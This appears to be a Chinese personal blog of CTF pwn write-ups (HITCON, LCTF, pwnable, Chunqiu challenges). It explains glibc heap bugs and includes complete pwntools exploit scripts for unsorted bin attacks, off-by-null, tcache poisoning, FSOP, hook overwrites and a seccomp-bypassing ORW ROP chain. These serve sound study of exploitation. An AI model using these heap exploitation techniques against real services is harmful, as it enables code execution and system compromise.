## HITCON Training lab14 magic heap

**难度:★**

功能可以说是非常常规了,保护照旧nx和canary

漏洞点是edit时大小是由自己定的,无限制溢出

**exp:**

```python
from pwn import *

r = process('./magicheap')

def create_heap(size, content):
    r.recvuntil(b":")
    r.sendline(b"1")
    r.recvuntil(b":")
    r.sendline(str(size))
    r.recvuntil(b":")
    r.sendline(content)

def edit_heap(idx, size, content):
    r.recvuntil(b":")
    r.sendline(b"2")
    r.recvuntil(b":")
    r.sendline(str(idx))
    r.recvuntil(b":")
    r.sendline(str(size))
    r.recvuntil(b":")
    r.sendline(content)

def del_heap(idx):
    r.recvuntil(b":")
    r.sendline(b"3")
    r.recvuntil(":")
    r.sendline(str(idx))

create_heap(0x20, b"dada")  # 0
create_heap(0x80, b"dada")  # 1
# in order not to merge into top chunk
create_heap(0x20, b"dada")  # 2

del_heap(1)

magic = 0x6020c0
fd = 0
bk = magic - 0x10

edit_heap(0, 0x20 + 0x20, b"a" * 0x20 + p64(0) + p64(0x91) + p64(fd) + p64(bk))
create_heap(0x80, b"dada")  #trigger unsorted bin attack
r.recvuntil(b":")
r.sendline(b"4869")
gdb.attach(r)
pause()
r.interactive()
```

## LCTF2018 PWN easy_heap

**难度:★★★**

保护全开

难度有一部分是来与堆tcache的不熟悉,以及其综合运用了unosrtedbin的许多相关利用点,主要还是太久没学,对堆的知识有些生分了

学习的第一道带tcache bin的堆题,借此巩固自己堆tchche的学习

程序在自己实现的读入函数中存在off-by-null的漏洞

最多可以添加10个chunk

如果释放chunk那么前7个是会进入tcache的

利用的主要点自然是off-by-null,达到overlapping或extended的效果

但由于tcache以及本题固定大小chunk的影响显然不能直接利用

于是在凑满tcache后,再释放三个相临的chunk(命名为A,B,C)使之合并,这样c的prev_size段就被写为了0x200,

只要put null在其inuse位再释放就可以将之前的chunk包括进来,如果此时ab有处于使用状态的,则可以借机达到double free的效果

之后修改__free_hook为onegadget或者system之类皆可

另外因为本题无修改功能,因此只能重新分配改写字段

**exp:**

```python
from pwn import*
p=process('./eh')
context(os='linux', arch='amd64', log_level='debug')

def cmd(idx):
	p.recvuntil(b'>')
	p.sendline(str(idx).encode())

def new(size, content):
	cmd(1)
	p.recvuntil(b'>')
	p.sendline(str(size).encode())
	p.recvuntil(b'> ')
	if len(content) >= size:
		p.send(content)
	else:
		p.sendline(content)

def delete(idx):
    cmd(2)
    p.recvuntil(b'index \n> ')
    p.sendline(str(idx).encode())

def show(idx):
    cmd(3)
    p.recvuntil(b'> ')
    p.sendline(str(idx).encode())
    return p.recvline()[:-1]

#第一步，构造堆大致布局,哪些chunk进入tcahce那些进入unsorted十分重要
for i in range(10):
	new(0x10,b'abcd')

for i in range(6):
	delete(i)

delete(9)#防止unsorted与top合并

for i in range(6, 9):
	delete(i)

#其实微微调整其他类似布局也是可以的
#此时三个unsorted已经合并完成，并且末尾的unosrted的prev_size已被修改为0x200
for i in range(10):
	new(0x10,b'a')

#第二步，开始利用off-by-null
for i in range(6):
	delete(i)

delete(8)#into tcache
delete(7)#into unsorted
new(0xf8,b'a')#get prev-8 which changed to 0 and put null in next's prev_size fields
delete(6)
delete(9)#trigger
#这几个顺序很重要
for i in range(7):
	new(0x10,b'a')

new(0x10,b'a')#get prev-7 and incise the big chunk made 0's fd,bk writed
libc_leak = u64(show(0).strip().ljust(8, b'\x00'))
libc = ELF('/home/aichch/glibc-all-in-one/libs/2.27-3ubuntu1.6_amd64/libc-2.27.so')
libc.address = libc_leak - 0x3ebca0 #get from gdb
# assign libc.address could admit us not to plus libc_base
new(0x10,b'a')
delete(1)
#delete(2)
#上面两个操作说是绕过检测，即因为之后会取出三次，则counts必然要符合条件，则至少要释放三次，因此上面的操作去掉一个也是可以的
delete(0)
delete(9)# 0 amd 9 point to the same chunk
#gdb.attach(p)
#pause()
#double free made point to itself
new(0x10, p64(libc.symbols['__free_hook'])) # 0 lifo find chunk by fd
new(0x10, b'win') # 1

one_gadget = libc.address + 0x4f302
new(0x10, p64(one_gadget))

# system("/bin/sh\x00")
delete(1)
p.interactive()
```

**小记0xb-0xc**

顺便学了个新技巧,libc.address在赋值为libcbase后,再得到的地址就已经自动加上了libcbase,不用另外自己加

其实有tcache的思路与无大差不差,只是存在一个优先级十分高的tcache,影响思路的具体执行

## HITCON 2018 PWN baby_tcache

**难度:★★★★**

保护全开

程序十分简单只有两个功能,malloc与free,不过程序越简单不代表越好,因为没有show函数,要想泄露信息变得难上加难

程序自带一个可能的off-by-null

wiki提供了两种思路,第一种需要爆破,第二种利用了io_file的知识,选择第二种

_IO_2_1_stdout等结构体位于libc段中,main_arena也位于libc段中,那么他们就有固定的偏移,并且这个偏移量并不太大,依此可以部分写达到目的,

_IO_2_1_stdout和main_arena除了后12位皆相等,不过我们只能写16位,这也就意味着exp只有十六分之一的成功率

**exp:**

```python
from pwn import*
libc=ELF('/home/aichch/glibc-all-in-one/libs/2.27-3ubuntu1.6_amd64/libc-2.27.so')
p=process('./bt')

context.binary='./bt'

def menu(num):
	p.sendlineafter(b"Your choice: ",str(num).encode())

def new(size,data=b'abc'):
    menu(1)
    p.sendlineafter(b"Size:",str(size).encode())
    p.sendafter(b"Data:",data)

def delete(idx):
    menu(2)
    p.sendlineafter("Index:",str(idx).encode())

new(0x500-0x8)  #0
new(0x30)#1
new(0x40)#2
new(0x50)#3
new(0x60)#4
new(0x4f8)#5
new(0x70)#6 avoid consolidate with top

delete(4)
new(0x68,b'a'*0x60+b'\x60\x06')  #4  put null in 5
delete(2) #into tcache，切割后fd和bk写入unsorted
delete(0) #写fd????
delete(5)  #unsorted and trigger consolidate 0 1 2 3 4

new(0x530) #使2的fd变为unsorted  idx->0

delete(4)# into tcache
gdb.attach(p)
pause()
new(0xa8, b'\x60\x27')#2760覆写2的fd部分,碰撞低地址16位,成功概率十六分之一

new(0x40)#取出 2->idx 4
new(0x3e, p64(0xfbad1800) + p64(0) * 3 + b'\x00')#把stdout取出来了

print(repr(p.recv(8)))
print("leak!!!!!!!!!")
info1 = p.recv(8)#观测得知这里是我们要的地址
print(repr(info1))
libc.address = u64(info1) - 0x3ed8b0
log.info("libc @ " + hex(libc.address))

new(0xa8, p64(libc.symbols['__free_hook']))#4 的fd
new(0x60)#取出4->idx 6
new(0x60, p64(libc.address + 0x4f302)) # one gadget with $rsp+0x40 = NULL再取出freehook-fakechunk
delete(0)#trigger
p.interactive()
```

挺难的,结合了io_file的知识

## pwnable_bookwriter

**难度:★★★**

checksec

```
[*] '/home/aichch/pwn/bw'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
    FORTIFY:  Enabled
```

libc是2.23

主要漏洞点:

1. 根据内存判断应该只能存储8个book,但是add函数判断时是if(a>8)结合函数功能会将一个book的size覆写为一个地址(一个很大的数值)
2. edit函数后会将book的size根据新输入的字符串调整,如果和下一个chunk的size连接起来就可以多写一个字节到下一个chunk
3. author长度为0x40时,可以向下继续泄露地址

利用核心:

1. 这题没有free功能,要想泄露libc就要对topchunk动手脚(本体可以修改其大小,再申请一个比修改后的size大的大小,使topchunk加入unsortedbin)
2. 具体的漏洞利用实现要用到FSOP

实现过程:

1. 泄露heap
2. 通过topchunk进入unsortedbin泄露libc
3. 第0个chunk大数字写伪造io_file和vtable
4. 申请chunk利用unsortedbin attack写IO_file并让fake_iofile加入到smallbin链并成功进入fake_io_list_all,并因为unsortedbin链损坏触发malloc_printer以此getshell

触发trigger(将IO_list_all-0x10视为chunk起始的话,size==0)

```c
for (;; )
  {
    int iters = 0;
    while ((victim = unsorted_chunks (av)->bk) != unsorted_chunks (av))
      {
        bck = victim->bk;
        if (__builtin_expect (victim->size <= 2 * SIZE_SZ, 0)
            || __builtin_expect (victim->size > av->system_mem, 0))
          malloc_printerr (check_action, "malloc(): memory corruption",
                           chunk2mem (victim), av);
```

**exp:**(有小概率失败,可能是aslr的影响)

```python
from pwn import *

context(arch='amd64',os='linux')
elf= ELF("./bw")
libc=ELF("/home/aichch/glibc-all-in-one/libs/2.23-0ubuntu11.3_amd64/libc-2.23.so")
p=process('./bw')

def add(size,content):
	p.sendlineafter(b'choice :',b'1')
	p.sendlineafter(b'page :',str(size).encode())
	p.sendafter(b'Content :',content)

def view(idx):
	p.sendlineafter(b"choice :",b"2")
	p.sendlineafter(b'page :',str(idx).encode())

def edit(idx,content):
	p.sendlineafter(b"choice :",b"3")
	p.sendlineafter(b"page :",str(idx).encode())
	p.sendafter(b"Content:",content)

def show():
	p.sendlineafter(b"choice :",b"4")

p.sendafter(b'Author :',b'a'*0x40)

add(0x18,b'a')
edit(0,b'a'*0x18)  #top chunk size edit

edit(0,b'\x00'*24+b'\xe1\x0f\x00')

# leak heap
show()
p.recvuntil(b'a'*64)
heap_addr = u64(p.recvline()[0:-1].ljust(8,b'\0'))
print(hex(heap_addr))
p.sendlineafter(b'(yes:1 / no:0) ',b'0')

add(0x1000,'a') #add top chunk to unsorted bin

for i in range(7):
    add(0x50,'a'*0x8)

view(3)
p.recvuntil('aaaaaaaa')
libc_addr  = u64(p.recvline()[0:-1].ljust(8,b'\0'))
libc.address = libc_addr - 0x3c4b78
print ('libc_base: ', hex(libc.address))
print ('libc_addr:', hex(libc_addr))
print ('system: ',hex(libc.symbols['system']))
print ('heap: ',hex(heap_addr))
print ("_IO_list_all: " + hex(libc.symbols['_IO_list_all']))

data = b'\0'*0x2b0
payload = b'/bin/sh\0'+p64(0x61)+p64(0)+p64(libc.symbols['_IO_list_all']-0x10)+p64(2)+p64(3)
payload=payload.ljust(0xc0,b'\x00')
payload += p64(0)
payload = payload.ljust(0xd8,b'\x00')
vtable = heap_addr + 0x2b0 +0xe0
payload += p64(vtable)
payload +=p64(0)*3+p64(libc.symbols['system'])

edit(0,data + payload)
#gdb.attach(p)
#pause()
p.recvuntil(b'Your choice :')
p.sendline(b'1')
p.recvuntil(b'Size of page :')
p.sendline(str(0x10).encode())

p.interactive()
```

**小记0xf**

## 2022春秋杯-torghast

**难度:★★★**

checksec

```
[*] '/home/aichch/pwn/pwn'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
```

程序要进行攻击的话,首先得成功通关关卡

需要通关有需要先取得GM权限

```c
if ( a1 == 4 )
 {
   if ( (unsigned __int64)mp5070[6 * dword_504C] > 0x5F5E0FE )
   {
     dword_5058 = 1;
     LODWORD(v1) = puts("Welcome GAME MASTER");
```

可以看到再进行比较的时候事先将mp转为无符号了

而在购买其他物品时,只比较了金钱是否大于0,而没有比较是否大于价格

**取得权限:**

```python
def game():
	p.sendline(b'1')
	p.sendline(b'1')
	p.sendline(b'1')
	p.sendline(b'2')
	p.sendline(b'1')
	p.sendline(b'2')
	p.sendline(b'1')
	p.sendline(b'2')
	p.sendline(b'1')
	p.sendline(b'2')
	p.sendline(b'4')
	p.sendline(b'1')
	p.sendline(b'1')
	p.sendline(b'4')
	p.recv()
```

在不合并的前提下释放两个非tcache范围内chunk再取出使他们的bk位置写上堆地址和libc地址,fd位因为一定会被覆盖一些所以不行

这样就得到了libc地址和堆地址(堆地址用于之后绕过overlap时的unlink)

程序在edit_player的时候会存在off-by-null漏洞

可以利用其向前overlap(非tcache chunk)

从而进一步达到uaf(两个指针指向同一个chunk)

将free_hook挂载入tcache中,之后取出(注意对应的counts[tc_idx]的值要先拉高)

之后就是常规的操作了

**exp:**

不知道是不是一开始的交互函数没写好,导致程序交互总是莫名其妙的卡住,五六次使用脚本只有一次符合预期,调试的时候可以说是极其折磨了,折腾了一天

```python
from pwn import*
p=process('./pwn')
libc=ELF('/home/aichch/glibc-all-in-one/libs/2.31-0ubuntu9_amd64/libc-2.31.so')

def game():
	p.sendline(b'1')
	p.sendline(b'1')
	p.sendline(b'1')
	p.sendline(b'2')
	p.recv()
	p.sendline(b'1')
	p.sendline(b'2')
	p.sendline(b'1')
	p.sendline(b'2')
	p.sendline(b'1')
	p.sendline(b'2')
	p.recv()
	p.sendline(b'4')
	p.sendline(b'1')
	p.sendline(b'1')
	p.sendline(b'4')
	p.recv()

def add(idx,size,content=b'a'*8):
	p.sendline(b'1')
	p.recv()
	p.send(str(idx).encode())
	p.sendafter(b'Size\n',str(size).encode())
	p.sendafter(b'Data\n',(content))
	p.recv()

def edit(idx,content):
	p.sendline(b'2')
	p.sendafter(b'To Change?\n',str(idx).encode())
	p.sendafter(b'Your Log:',content)
	p.recv()

def delete(idx):
	p.sendline(b'3')
	p.sendafter(b'To Delete:\n',str(idx).encode())
	p.recv()

def log(idx):
	p.sendline(b'2')
	p.sendlineafter(b'User?\n',str(idx).encode())
	sleep(1)
	p.sendline(b'1')
	p.sendline(b'3')
	p.recvuntil(b'a'*8)

def dbg():
	gdb.attach(p)
	pause()

game()
p.sendline(b'3')
add(1,0x410)
add(2,0x410)#防止两个chunk合并
add(3,0x410)
add(4,0x410)#防止与topchunk合并
delete(1)
delete(3)
add(1,0x410)
add(3,0x410)
p.sendline(b'4')
log(3)
libc_address=u64(p.recvuntil(b'\x7f').ljust(8,b'\x00'))
p.sendline(b'4')
log(1)
heap_3=u64(p.recv(6).ljust(8,b'\x00'))
libc.address=libc_address-96-0x1ebb80
print(hex(libc.address))
print(hex(heap_3))
free_hook=libc.sym['__free_hook']
system=libc.sym['system']

heap_5=heap_3+0x840#调试计算
p.sendline(b'4')
p.sendline(b'3')
edit(3,p64(heap_5))#记录地址
p.recv()
add(5,0x18)#off-by-null
add(6,0x4f0)
add(15,0x10)#防止与topchunk合并
edit(5,p64(heap_3-0x8)+p64(heap_3)+p64(0x20))#绕过合并时的unlink检测,prev_size记得填

delete(6)#触发合并
add(10,0x110)#现在10和5指向同一个chunk

add(7,0x110)#拉高对应count[idx]

delete(7)
delete(10)

edit(5,p64(free_hook))#挂载hook

add(8,0x110,b'/bin/sh\x00')
add(9,0x110,p64(system))
p.sendline(b'3')
p.sendafter(b'To Delete:\n',b'8')

p.interactive()
```

**小记0x10-0x12**

## HITCON2019-one_punch man

**难度:★★★**

checksec

```
[*] '/home/aichch/pwn/op'
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
```

and沙盒

```
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x01 0x00 0xc000003e  if (A == ARCH_X86_64) goto 0003
 0002: 0x06 0x00 0x00 0x00000000  return KILL
 0003: 0x20 0x00 0x00 0x00000000  A = sys_number
 0004: 0x15 0x00 0x01 0x0000000f  if (A != rt_sigreturn) goto 0006
 0005: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0006: 0x15 0x00 0x01 0x000000e7  if (A != exit_group) goto 0008
 0007: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0008: 0x15 0x00 0x01 0x0000003c  if (A != exit) goto 0010
 0009: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0010: 0x15 0x00 0x01 0x00000002  if (A != open) goto 0012
 0011: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0012: 0x15 0x00 0x01 0x00000000  if (A != read) goto 0014
 0013: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0014: 0x15 0x00 0x01 0x00000001  if (A != write) goto 0016
 0015: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0016: 0x15 0x00 0x01 0x0000000c  if (A != brk) goto 0018
 0017: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0018: 0x15 0x00 0x01 0x00000009  if (A != mmap) goto 0020
 0019: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0020: 0x15 0x00 0x01 0x0000000a  if (A != mprotect) goto 0022
 0021: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0022: 0x15 0x00 0x01 0x00000003  if (A != close) goto 0024
 0023: 0x06 0x00 0x00 0x7fff0000  return ALLOW
 0024: 0x06 0x00 0x00 0x00000000  return KILL
```

**主要利用的就是retire这个函数在free后没有置零,从而可以uaf**

程序有一个backdoor函数,但是直接看可以看到其本身也只是常规的申请chunk

不存在什么特殊功能

不过这题看正常分配chunk函数用的是calloc

因此不会直接取出tcache中的chunk

因此就需要用到backdoor中的malloc去除tcache来进行攻击了

libc版本是2.29,unsortedbin attack被削废了

难度不小,看了看师傅们的博客

主要有两种思路

### 思路一

主要是利用tcache在bins中找到所需的chunk后会将多余的该chunk填充入未满的tcache,来达到类似unsortedbin的攻击方式

1. 泄露heap基址,libc基址
2. 利用unsorted切割割出两个small chunk
3. uaf写后来的small chunk的bk为目的地址
4. 申请一个0x220的chunk,利用uaf写fd为__malloc_hook
5. 申请small chunk,触发放入tcache
6. backdoor申请出__malloc_hook
7. 写__malloc_hook为跳转栈到可控区
8. 在栈上构造orw_rop流,通过__malloc_hook调用

small chunk之所以不直接申请对应大小,是因为要使得他能放入small bin就需要tcache满,而tcache满就无法触发放入tcache

**exp:**

```py
from pwn import*

context.binary='./op'

elf=ELF('./op')

    #some gadgets
	# 0x000000000008cfd6: add rsp, 0x48; ret;
	# 0x0000000000026542: pop rdi; ret;
	# 0x000000000012bdcgot9: pop rdx; pop rsi; ret;
	# 0x0000000000047cf8: pop rax; ret;
	# 0x00000000000cf6c5: syscall; ret;

def cmd(c):
	p.recvuntil("> ")
	p.sendline(str(c).encode())

def alloc(idx,content):
	cmd(1)
	p.recvuntil("idx: ")
	p.sendline(str(idx).encode())
	p.recvuntil("name: ")
	p.send(content)

def delete(idx):
	cmd(4)
	p.recvuntil("idx: ")
	p.sendline(str(idx).encode())

def show(idx):
	cmd(3)
	p.recvuntil("idx: ")
	p.sendline(str(idx).encode())

def edit(idx,content):
	cmd(2)
	p.recvuntil("idx: ")
	p.sendline(str(idx).encode())
	p.recvuntil("name: ")
	p.send(content)

def dbg():
	gdb.attach(p)
	pause()

def main():
	global p
	p=process('./op')
	alloc(0,b'a'*0xf0)
	alloc(1,b'a'*0xf0)
	delete(0)
	delete(1)
	show(1)
	p.recvuntil(": ")
	heap_base=u64(p.recvuntil("\n",drop=True).ljust(8,b"\x00")) - 0x260
	info("heap : " + hex(heap_base))
	for i in range(7):
		alloc(0,b'a'*0x400)
		delete(0)
	for i in range(4):
		alloc(0,b'a'*0xf0)
		delete(0)
	for i in range(2):
		alloc(i,b'a'*0x400)
	delete(0)
	show(0)
	p.recvuntil(": ")
	libc.address=u64(p.recvuntil("\n",drop=True).ljust(8,b"\x00")) - 0x1e4ca0
	info("libc : " + hex(libc.address))
	alloc(1,b'a'*0x300)
	alloc(2,"A"*0x400)
	alloc(1,"A"*0x400)
	delete(2)
	alloc(1,b'a'*0x300)
	alloc(1,b'a'*0x400)
	alloc(0,b'a'*0x210)

	payload = b"\x00"*0x108+b"flag.txt"+b"\x00"*(0x8+0x1f0)+p64(0x101)+p64(heap_base+0x27d0)+p64(heap_base+0x30-0x10-5)
	edit(2,payload)
	delete(0)
	alloc(2,b'a'*0xf0)
	edit(0,p64(libc.symbols['__malloc_hook']))
	#dbg()
	cmd(50056)
	p.send(b"C"*8)
	cmd(50056)
	p.send(p64(libc.address+0x000000000008cfd6))
	p_rdi = 0x0000000000026542+libc.address
	p_rdx_rsi = 0x000000000012bdc9+libc.address
	p_rax = 0x0000000000047cf8+libc.address
	syscall_ret = 0x00000000000cf6c5+libc.address

	payload = p64(p_rdi)+p64(heap_base+0x2df8)+p64(p_rdx_rsi)+p64(0)*2+p64(p_rax)+p64(2)+p64(syscall_ret)
	payload += p64(p_rdi)+p64(3)+p64(p_rdx_rsi)+p64(0x80)+p64(heap_base+0x2d00)+p64(p_rax)+p64(0)+p64(syscall_ret)
	payload += p64(p_rdi)+p64(1)+p64(p_rax)+p64(1)+p64(syscall_ret)
	payload += p64(p_rdi)+p64(0)+p64(p_rax)+p64(0)+p64(syscall_ret)
	payload = payload.ljust(0x100,b"\x00")

	alloc(2,payload)
	p.interactive()

if __name__=='__main__':
	libc=ELF('/home/aichch/glibc-all-in-one/libs/2.29-0ubuntu2_amd64/libc-2.29.so')
	main()
```

### 思路二

通过在tcache上伪造chunk,通过对chunk的count联合伪造size,0x20,0x30chunk的地址伪造fd,bk,以此进行unlink

1. 泄露heap基址,libc基址
2. 利用前一个泄露libc的chunk(其它chunk也行)来uaf,并多次double free布置tcache结构体中的fake chunk
3. uaf修改一个chunk来触发unlink_tcache中的fake chunk
4. 触发unlink
5. 分配出tcahe_perthread_struct,在0x220写上free_hook
6. 选择一个chunk布置好各类参数
7. free触发

其中3的具体步骤是:

1. free一个0x21的chunk
2. free一个0x31的chunk
3. free一个0x3a1的chunk
4. free两个0x3b1的chunk

其中0下21和0x31的chunk要是同一个

**exp:**

```py
from pwn import *

context.arch = 'amd64'

def debug(addr,PIE=True):
	if PIE:
		text_base = int(os.popen("pmap {}| awk '{{print $1}}'".format(p.pid)).readlines()[1], 16)
		gdb.attach(p,'b *{}'.format(hex(text_base+addr)))
	else:
		gdb.attach(p,"b *{}".format(hex(addr)))

def cmd(c):
	p.recvuntil("> ")
	p.sendline(str(c))

def add(idx,name):
	cmd(1)
	p.recvuntil("idx: ")
	p.sendline(str(idx))
	p.recvuntil("name: ")
	p.send(name)
def dele(idx):
	cmd(4)
	p.recvuntil("idx: ")
	p.sendline(str(idx))

def show(idx):
	cmd(3)
	p.recvuntil("idx: ")
	p.sendline(str(idx))

def edit(idx,name):
	cmd(2)
	p.recvuntil("idx: ")
	p.sendline(str(idx))
	p.recvuntil("name: ")
	p.send(name)

def main(host,port=26976):
	global p
	if host:
		p = remote(host,port)
	else:
		p = process("./op")
		# debug(0x0000000000015BB)
		#gdb.attach(p,"b *setcontext+53")

	add(2, 'a' * 0x217)
	for i in range(2):
		add(0, 'a' * 0x217)
		dele(0)
	show(0)
	p.recvuntil(": ")
	heap = u64(p.recvuntil("\n",drop=True).ljust(8,b"\x00")) - 0x480
	for i in range(5):
		add(0, 'a' * 0x217)
		dele(0)
	dele(2)
	show(2)
	p.recvuntil(": ")
	libc.address = u64(p.recvuntil("\n",drop=True).ljust(8,b"\x00")) - 0x1e4ca0
	info("heap : " + hex(heap))
	info("libc : " + hex(libc.address))

	length = 0xe0
	add(0, 'a' * length)
	add(0, 'a' * 0x80)
	edit(2, b'\x00' * length + p64(0) + p64(0x21))
	dele(0)

	edit(2, b'\x00' * length + p64(0) + p64(0x31))
	dele(0)
	gdb.attach(p)
	pause()
	edit(2, b'\x00' * length + p64(0) + p64(0x3a1))
	dele(0)

	for i in range(3):
		add(1, 'b' * 0x3a8)
		dele(1)

	edit(2, b'\x00' * length + p64(0x300) + p64(0x570) + p64(0) + p64(0) + p64(heap + 0x40) + p64(heap + 0x40))

	dele(0)
	add(0, b'c' * 0x100 + p64(libc.symbols['__free_hook']))
	cmd(str(50056))
	# 0x000000000012be97: mov rdx, qword ptr [rdi + 8]; mov rax, qword ptr [rdi]; mov rdi, rdx; jmp rax;
	p.send(p64(libc.address+0x000000000012be97))#just edit hook not chunk
	# 0x7f903816ae35 <setcontext+53>:	mov    rsp,QWORD PTR [rdx+0xa0]
	# 0x7f903816ae3c <setcontext+60>:	mov    rbx,QWORD PTR [rdx+0x80]
	# 0x7f903816ae43 <setcontext+67>:	mov    rbp,QWORD PTR [rdx+0x78]
	# 0x7f903816ae47 <setcontext+71>:	mov    r12,QWORD PTR [rdx+0x48]
	# 0x7f903816ae4b <setcontext+75>:	mov    r13,QWORD PTR [rdx+0x50]
	# 0x7f903816ae4f <setcontext+79>:	mov    r14,QWORD PTR [rdx+0x58]
	# 0x7f903816ae53 <setcontext+83>:	mov    r15,QWORD PTR [rdx+0x60]
	# 0x7f903816ae57 <setcontext+87>:	mov    rcx,QWORD PTR [rdx+0xa8]
	# 0x7f903816ae5e <setcontext+94>:	push   rcx
	# 0x7f903816ae5f <setcontext+95>:	mov    rsi,QWORD PTR [rdx+0x70]
	# 0x7f903816ae63 <setcontext+99>:	mov    rdi,QWORD PTR [rdx+0x68]
	# 0x7f903816ae67 <setcontext+103>:	mov    rcx,QWORD PTR [rdx+0x98]
	# 0x7f903816ae6e <setcontext+110>:	mov    r8,QWORD PTR [rdx+0x28]
	# 0x7f903816ae72 <setcontext+114>:	mov    r9,QWORD PTR [rdx+0x30]
	# 0x7f903816ae76 <setcontext+118>:	mov    rdx,QWORD PTR [rdx+0x88]
	# 0x7f903816ae7d <setcontext+125>:	xor    eax,eax
	# 0x7f903816ae7f <setcontext+127>:	ret
	# 00000000000026542: pop rdi; ret;
	# 0x000000000012bdc9: pop rdx; pop rsi; ret;
	# 0x0000000000047cf8: pop rax; ret;
	# 0x00000000000cf6c5: syscall; ret;x
	p_rdi = 0x0000000000026542+libc.address
	p_rdx_rsi = 0x000000000012bdc9+libc.address
	p_rax = 0x0000000000047cf8+libc.address
	syscall_ret = 0x00000000000cf6c5+libc.address
	payload = p64(libc.symbols["setcontext"]+53)+p64(heap+0x1ac0)
	payload += b'flag.txt'+b'\x00'*8
	payload += p64(0)*9	#offset 0x68
	payload += p64(heap+0x1ad0)	#rdi
	payload += p64(0)		#rsi
	payload += p64(heap+0x2000)	#rbp
	payload += p64(0)*2		#rbx and rdx
	payload += p64(0)*2
	payload += p64(heap+0x1b78)	# rsp
	payload += p64(p_rax)		#rcx
	payload += p64(0xdeadbeef)
	payload += p64(2)
	payload += p64(syscall_ret)
	payload += p64(p_rdi)+p64(3)+p64(p_rdx_rsi)+p64(0x80)+p64(heap+0x2d00)+p64(p_rax)+p64(0)+p64(syscall_ret)
	payload += p64(p_rdi)+p64(1)+p64(p_rax)+p64(1)+p64(syscall_ret)
	edit(1,payload)

	dele(1)
	p.interactive()

if __name__ == "__main__":
	libc = ELF("/home/aichch/glibc-all-in-one/libs/2.29-0ubuntu2_amd64/libc-2.29.so",checksec=False)
	main(args['REMOTE'])
```

# 拾遗

## 0x1chunk地址

程序(有缓冲)在运行中进行第一次io操作时**(i操作申请一个,o操作申请一个)**,都会申请两个chunk(应该是stdin和stdout的缓冲区)

不过还不确定跟环境有没有关系

**已知：**

1. 如果程序有setbuf(stdin/stdout/stderr,0)操作的话就只会申请一个chunk了,且是大小结尾为0x90那个(应该是stdout的缓冲区)，对单独程序可以先行调试看看——-**与setbuf有关**
2. 又发现有没有这两个chunk还跟**动态库libc和动态链接器ld的版本有关系**，原装环境存在iochunk,但在切换动态版本后却没有这两个chunk，切换动态库和链接器后再次调试确定———**与动态版本有关**
3. 还与程序唤起方式有关**,gdb唤起**与**pwntools唤起**亦有差异,二者可能一个有一个没有——-**与唤起方式有关**

在固定环境下,由于页对齐的原因,申请的chunk的地址低位一般都是固定的,可以用gdb观测,依此通过partial overwrite等我们能够达到许多目的

## 0x2hook执行参数

```c
  void (*hook) (void *, const void *)
    = atomic_forced_read (__free_hook);
  if (__builtin_expect (hook != NULL, 0))
    {
      (*hook)(mem, RETURN_ADDRESS (0));
      return;
    }
//_libc_free
  void *(*hook) (size_t, const void *)
    = atomic_forced_read (__malloc_hook);
  if (__builtin_expect (hook != NULL, 0))
    return (*hook)(bytes, RETURN_ADDRESS (0));
//_libc_malloc
  void *(*hook) (void *, size_t, const void *) =
    atomic_forced_read (__realloc_hook);
  if (__builtin_expect (hook != NULL, 0))
    return (*hook)(oldmem, bytes, RETURN_ADDRESS (0));
//_libc_realloc
```

可以看到,hook不为空时,执行hook指向函数时的参数是由其包装函数决定的

1. free执行时,是以所要释放chunk的mem指针作为参数
2. malloc和realloc都是以申请chunk大小(用户申请,非实际大小)为参数

对于2来说,hook基本只能是onegadget了

但对于1来说,若在chunk中填入一些字符(如/bin/sh),则**除了onegadget外,也可以直接调用system等函数**,这题就是这样

## 0x3mmap所分配chunk

当申请chunk大小大于或接近top_chunk时,会创建mmap段并在mmap段中分配

分配的chunk的实际地址就是该mmap段的开始地址

且mmap段与libc.so段之间的偏移是固定的

在不能泄露libc的情况下可以用其相对偏移得到libc地址

## 0x4双hook配合

大多数时候,malloc_hook和realloc_hook(二者地址相邻)的fastbinchunk伪造都能寻找到合适的fakechunk,但free_hook则更难找到

当one_gadget直接使用都不能满足条件时,则要先跳转到realloc进行栈帧调整(调整多少,可以通过跳转偏移来控制),之后调用realloc_hook执行onegadget

## 0x5.fini_array

程序正常退出时会由_dl_fini(_dl_fini+823左右)调用`.fini_array`地址处的函数，**不过只能利用一次**。只能利用一次是因为栈上的环境等肯定变化了，返回地址等自然也变化了

在没开pie的情况下利用还是很简单的

## 0x6调试细节

一直以来都被这个调试搞得很烦,gdb常常不在exp中我所需要的地方开始,偶尔还不能加载符号表…

苦于找不到相关的资料,只能摸索,总算找到解决方案了

### 环境问题

**程序由gdb运行和pwntools运行这两种方式,唤起的程序的环境有些许不同**

### 符号表

先说有时候无法加载符号表,导致无法正常调试

多次实验后发现起因是—exp一路打通了shell所导致

**解决方案:**在p.interactive()函数前使用命令**sleep(1)或pause()**使得程序停下来

这样便能加载符号表了

### 合适的调试起始位置

经常attach上去发现不是自己想要的位置,导致调试困难

**解决方案:**在gdb.attach()下方使用命令**sleep(1)或pause()**使得程序停下来,然后再**配合backtrace**找到合适的断点,进入正确的流程便可,(有时会被read卡住,需要再发送点东西)

需要注意如果没找到合适的断点的话,可能会出现一些奇怪的错误

**注意:**gdb后组合pause可能会致使发生一些原本不存在的牛马问题

### 另一种调试方式

由于pwntools中gdb常用是attach附加到一个进程上,所以完全可以,在python终端中早早打开gdb,然后在命令行中输入交互指令并发送,然后在gdb中逐步向下运行到需要调试的地方,(有时会被read卡住,需要再发送点东西)

## 0x7main_arena偏移的获取

因为不能直接搜索符号main_arena,所以只能间接获得

`main_arena_offset = libc.symbols['__malloc_hook'] + 0x10`

即main_arena在__malloc_hook向后0x10处

## 0x8calloc分配的chunk

